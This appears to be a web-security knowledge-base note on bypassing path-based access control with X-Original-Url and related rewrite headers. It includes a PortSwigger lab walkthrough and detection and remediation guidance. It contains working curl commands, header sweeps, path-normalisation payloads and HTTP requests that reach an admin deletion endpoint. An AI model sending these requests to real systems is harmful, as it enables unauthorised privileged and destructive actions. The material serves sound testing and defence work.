# URL-based access control can be circumvented

The front end blocks `/admin` by inspecting the request path. The back end decides which handler to run by reading `X-Original-Url`. Two components disagree about what the request is for, and the attacker supplies the header that decides it.

> [!warning] Authorised use only
> This request reaches an administrative action directly — in the lab, user deletion. The request that proves the bypass and the request that performs the destructive action are the same request. On a real target, prove it against a benign administrative endpoint and stop there.

---

## Overview

Every bypass in this family comes from an access-control decision resting on attacker-controlled data. Here the data is a **proxy header**, and the flaw is structural: the check and the routing are performed by different systems, reading different fields, with no agreement between them.

```text
                  ┌─ front end ─────────────┐   ┌─ back end ──────────────┐
POST / HTTP/2     │ path = "/"              │   │ path = X-Original-Url   │
X-Original-Url:   │ "/" is public → ALLOW   │──►│ = "/admin/delete"       │
  /admin/delete   │                         │   │ → runs the deletion     │
                  └─────────────────────────┘   └─────────────────────────┘
```

The front end is not wrong about its own view of the request. It is answering a question about a different request than the one that gets executed. This is the same class of desynchronisation that underlies [[HTTP-Desync-and-Caching/Readme|request smuggling]] — two parsers, one message, divergent interpretations — applied to authorisation rather than message framing.

Classification: vertical privilege escalation, [CWE-284](https://cwe.mitre.org/data/definitions/284.html) *Improper Access Control*, with the mechanism named by [CWE-441](https://cwe.mitre.org/data/definitions/441.html) *Unintended Proxy or Intermediary*.

---

## How It Works

### Where `X-Original-Url` comes from

The header is not an attacker invention — it is legitimate infrastructure. Reverse proxies and URL-rewriting layers use headers of this shape to preserve the client's original request line after rewriting it internally:

| Header | Origin |
| --- | --- |
| `X-Original-URL` | Microsoft IIS URL Rewrite; Symfony and other frameworks honour it |
| `X-Rewrite-URL` | Same family, used by several rewrite modules |
| `X-Forwarded-Path`, `X-Original-Path` | Various proxies and ingress controllers |
| `X-Forwarded-For`, `X-Forwarded-Host`, `X-Forwarded-Proto` | The same trust problem for client address, host and scheme |

The application supports them because a proxy in front of it is expected to set them. The vulnerability is that **nothing verifies the header actually came from that proxy.** A header set by a trusted intermediary and a header set by the client are byte-identical on arrival.

### Why the front-end rule was written at all

Path-based rules at the edge are attractive: one nginx `location` block or WAF rule appears to protect the entire administrative surface without touching application code. It is centralised, cheap, and visible to the security team. It is also enforcing on a field the back end may not be using.

### The wider family

The same disagreement produces bypasses through path handling generally, and these are worth testing alongside the header:

```text
/admin          blocked
/Admin          case-sensitive edge rule, case-insensitive back end
/admin/         trailing slash normalised differently by each side
/./admin        dot-segment resolved by one and not the other
/%2e/admin      percent-encoding decoded at different stages
/admin%00       null byte truncating one parser's view
/api/../admin   traversal normalised after the check
```

---

## Finding It

**1. Establish the block.** Confirm the direct request is refused, so you know the edge rule exists:

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -H "Cookie: session=$LOW" https://target.example.com/admin/delete
```

**2. Request a permitted path and move the target into the header.**

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -H "Cookie: session=$LOW" \
  -H 'X-Original-URL: /admin/delete' \
  https://target.example.com/
```

A response that differs from the ordinary `/` response — different status, different length — means the header is being honoured.

**3. Sweep the header family.** Different stacks honour different names:

```bash
for h in X-Original-URL X-Rewrite-URL X-Original-Path X-Forwarded-Path; do
  printf '%-20s ' "$h"
  curl -sS -o /dev/null -w '%{http_code} len=%{size_download}\n' \
    -H "Cookie: session=$LOW" -H "$h: /admin" https://target.example.com/
done
```

**4. Test path-normalisation variants** from the table above against the blocked path directly.

**5. Confirm the side effect, not the status.** A `200` proves the back end served something. Verify the administrative action actually occurred — re-read the user list, check the role. This is the step that separates a real finding from a header the application quietly ignored.

**6. Check `X-Forwarded-For` while you are there.** Applications that IP-allowlist an admin surface frequently trust the same header family for client address, which is the identical flaw against a different control.

> [!tip]
> Burp's **Param Miner** extension automates discovery of honoured headers, including the rewrite family, and is considerably faster than a manual sweep on an unfamiliar stack.

---

## Exploitation

### Lab walkthrough — PortSwigger `url-based-access-control-can-be-circumvented`

The lab's front end blocks any request whose path begins `/admin`, while the back end routes on `X-Original-Url`.

1. Log in as `wiener` and confirm `/admin` is blocked.
2. Send a request to a permitted path with the target in the header, and observe that the admin panel content is returned:

   ```http
   GET / HTTP/2
   Host: target-lab.web-security-academy.net
   X-Original-Url: /admin
   Cookie: session=REDACTED
   ```

3. The deletion endpoint takes `username` as a query parameter. Because the header carries the path, the parameter must go on the *visible* request line:

   ```http
   GET /?username=carlos HTTP/2
   Host: target-lab.web-security-academy.net
   X-Original-Url: /admin/delete
   Cookie: session=REDACTED
   ```

4. Carlos is deleted and the lab is solved.

Lab: <https://portswigger.net/web-security/access-control/lab-url-based-access-control-can-be-circumvented>

> [!note]
> Step 3 is the detail that catches people out. The header replaces the *path*; the query string still comes from the request line the front end saw. Parameters must be placed where the back end will look for them after rewriting.

---

## Impact

- **Complete bypass of the perimeter access-control layer**, including every route it was believed to protect — not just the one demonstrated.
- **Vertical escalation to administrative functionality**, with destructive actions immediately available.
- **A false compliance position.** Teams relying on an edge rule commonly document the admin surface as protected, so this finding invalidates a control that appears in architecture diagrams and audit evidence rather than only in code.
- **Systemic scope.** If the header is honoured, it is honoured everywhere, so every path-based rule at the edge is simultaneously void.

---

## Detection

The bypass leaves an unusually clean signature, because the header is one that should never arrive from outside your infrastructure.

- **Rewrite-family headers arriving from clients — the decisive rule.** `X-Original-URL`, `X-Rewrite-URL` and their relatives should be set *by* your proxy, never received *from* the internet. Log them at the outermost edge and alert on any occurrence. There is no benign first-party traffic that produces them, which makes this close to a zero-false-positive detection.
- **Front-end and back-end path disagreement.** Log the path as each tier sees it and compare. Divergence between what the edge evaluated and what the application dispatched is the vulnerability itself, expressed as telemetry. This is the most complete detection and requires correlating logs across tiers.
- **Privileged handler execution with no matching edge log entry for that path.** The application recorded a request to `/admin/delete`; the proxy recorded a request to `/`. That mismatch is the attack.
- **Path-normalisation anomalies** — `%2e`, `%00`, doubled slashes, mixed case, traversal sequences on privileged prefixes. Noisier than the header rule, but it covers the variants that need no header at all.
- **Administrative actions from principals lacking the role**, the authoritative late signal common to this whole module.

> [!note]
> **Where the logging usually fails.** Most deployments log the *rewritten* path at the application and the *original* path at the proxy, and never join them. Without that join the two tiers each report a perfectly ordinary request. Capture both, with a shared request identifier, or this class stays invisible.

---

## Remediation

### 1. Strip untrusted headers at the perimeter

The outermost proxy removes `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-*` and every similar header from inbound requests before setting its own. This is the direct fix and it is a configuration change:

```nginx
# Clear anything a client sent; set only what we vouch for.
proxy_set_header X-Original-URL "";
proxy_set_header X-Rewrite-URL  "";
proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
```

### 2. Authorise in the application, not at the edge

The application knows which handler it is about to run and which principal is asking. Enforce there, on the route identity rather than on a string comparison against a path. The edge rule becomes defence in depth instead of the boundary.

### 3. Make the back end ignore rewrite headers unless the hop is trusted

Where the framework honours them by default — IIS URL Rewrite, some Symfony configurations — disable that behaviour or bind it to a trusted-proxy list. Configure the trusted-proxy setting your framework provides rather than assuming a private network is sufficient.

### 4. Normalise the path once, early, and authorise on the result

Decode, resolve dot-segments and canonicalise case *before* the authorisation decision, and pass the canonical form onward. Two components normalising independently is what creates the disagreement.

### 5. Reduce the number of parsers

Every additional tier that interprets the request is another chance to disagree. Where a rule can live in one place, put it there.

### 6. Test the bypass in CI

For each edge-protected path, assert that the rewrite headers, the encoding variants and the case variants all still deny.

---

## References

- [PortSwigger Web Security Academy — URL-based access control can be circumvented](https://portswigger.net/web-security/access-control/lab-url-based-access-control-can-be-circumvented)
- [PortSwigger Research — Practical Web Cache Poisoning (header handling and trust)](https://portswigger.net/research/practical-web-cache-poisoning)
- [OWASP WSTG — 4.5.2 Testing for Bypassing Authorization Schema (WSTG-ATHZ-02)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/02-Testing_for_Bypassing_Authorization_Schema)
- [CWE-284 — Improper Access Control](https://cwe.mitre.org/data/definitions/284.html)
- [CWE-441 — Unintended Proxy or Intermediary ('Confused Deputy')](https://cwe.mitre.org/data/definitions/441.html)
- [RFC 9110 §7.7 — Message forwarding and intermediaries](https://www.rfc-editor.org/rfc/rfc9110.html#name-message-forwarding)

---

## Related

- [[Method-based-access-control-can-be-circumvented]] — the sibling: the check bound to a verb instead of a path.
- [[Referer-based-access-control]] — the sibling: the check resting on a spoofable header.
- [[Unprotected-Admin-Functionality]] — the same admin surface with no check at all.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the parent model.
- [[Source-Code-Review-Methodology]] — locating framework settings that honour rewrite headers.
